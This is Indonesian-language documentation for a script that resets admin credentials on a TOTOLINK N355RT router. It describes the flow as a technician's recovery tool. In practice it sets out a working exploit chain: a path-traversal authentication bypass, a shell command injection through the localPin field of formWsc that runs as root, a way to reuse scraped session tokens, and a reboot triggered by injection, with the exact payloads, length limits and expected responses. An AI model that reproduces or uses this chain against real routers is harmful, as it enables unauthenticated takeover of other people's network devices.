# Flow Request/Response

Ringkasan alur yang diimplementasikan `totolink_reset.py` dan diverifikasi pada TOTOLINK N355RT-Ad V1.0.0-B20230804.1835.

```text
               +------------------------------+
               |  Komputer teknisi / tool     |
               +--------------+---------------+
                              |
                              | HTTP :80
                              v
               +------------------------------+
               |  Boa/0.94.14rc21 (TOTOLINK)  |
               |  dispatcher: /boafrm/*       |
               +------------------------------+

1) RECON
   GET /login.htm
     -> 200, <title>TOTOLINK</title>
   POST /boafrm/formLogin   body: {"topicurl":"getting/IsOrgUserPass"}
     -> {"isorgpass":"no","isorgadmin":"no"}   (fresh/custom creds)

2) AUTH BYPASS CHECK
   POST /boafrm/formNoSuchHandler                      -> 302 login.htm   (ditolak)
   POST /login.htm/../boafrm/formNoSuchHandler         -> 404 Not Found   (dispatcher tercapai)
   (path mentah; curl --path-as-is / http.client)

3) RESET KREDENSIAL (fresh, belum ada sesi)
   Untuk VAR di [USER_NAME, USER_PASSWORD, DEF_USER_NAME, DEF_USER_PASSWORD]:
     POST /login.htm/../boafrm/formWsc
     Content-Type: application/x-www-form-urlencoded
     body: localPin=<lead>;flash set <VAR> <VALUE>;#&submit-url=/login.htm
       -> 302 Location: http://<IP>/countDownPage.htm?t=...
       -> handler delay ~5-10 dtk, router reload singkat
     tunggu GET /login.htm -> 200 (poll tiap 2 dtk, timeout 180 dtk)

   Verifikasi:
     POST /boafrm/formLogin
     body: {"topicurl":"setting/setUserLogin","username":"<user>","userpass":"<pass>",...}
       -> 200 body kosong  = SUKSES
       -> lgerr6           = username salah
       -> lgerr8           = password salah
     GET /home.htm -> 200 (terautentikasi)

4) FALLBACK BILA IP SUDAH PUNYA SESI LOGIN
   POST /login.htm/../boafrm/formWsc (tanpa sessionCheck)
     -> 403 "Your client does not have permission to change the settings."
   GET /logout.htm (terautentikasi)
     -> 200, <input name="sessionCheck" ... value="<32hex>">
   POST /login.htm/../boafrm/formWsc
     body: sessionCheck=<32hex>&localPin=...&submit-url=/login.htm
     -> 302 countDownPage.htm (diterima)
   (token di-cache untuk injeksi berikutnya)

5) LOGOUT / REBOOT (opsional)
   POST /boafrm/formLogout  body: sessionCheck=<32hex>&return-url=/login.htm
     -> /home.htm kembali 302, tetapi state IP login bisa bertahan sampai reboot/timeout.
   Reboot via injeksi: localPin=1;reboot;#  (perlu sesi/token)
     -> router down ~20-30 dtk, lalu fresh (bypass tanpa token bekerja lagi).
```

## Detail payload

```text
Handler formWsc (firmware yang diuji):
  sprintf(cmd, "flash set HW_WLAN0_WSC_PIN %s", localPin)   // cmd[100]
  system(cmd)                                               // root

localPin = "<lead>;flash set <VAR> <VALUE>;#"
  lead default "1"  -> HW_WLAN0_WSC_PIN menjadi "1"
  lead 8 digit      -> sekaligus memulihkan PIN WPS (--wps-pin)

Batas panjang:
  panjang("flash set HW_WLAN0_WSC_PIN ") + panjang(localPin) < 100
  27 + len("<lead>;<cmd>;#") < 100
  Contoh terpanjang tool: "<8 digit>;flash set DEF_USER_PASSWORD <15 char>;#" -> 81 byte total
```

## Kode status penting

| Status | Arti |
|---|---|
| `302` + `Location: .../countDownPage.htm` | Injeksi/handler diterima dan dieksekusi |
| `302` + `Location: .../login.htm` | Request ditolak (auth) atau bukan bypass |
| `403` + "Your client does not have permission..." | Butuh `sessionCheck` (IP sedang login) |
| `404` pada handler | Handler tidak ada / firmware berbeda |
| `200` body kosong pada `formLogin` | Login sukses |
| `200` body berisi `lgerr6` / `lgerr8` | Username / password salah |
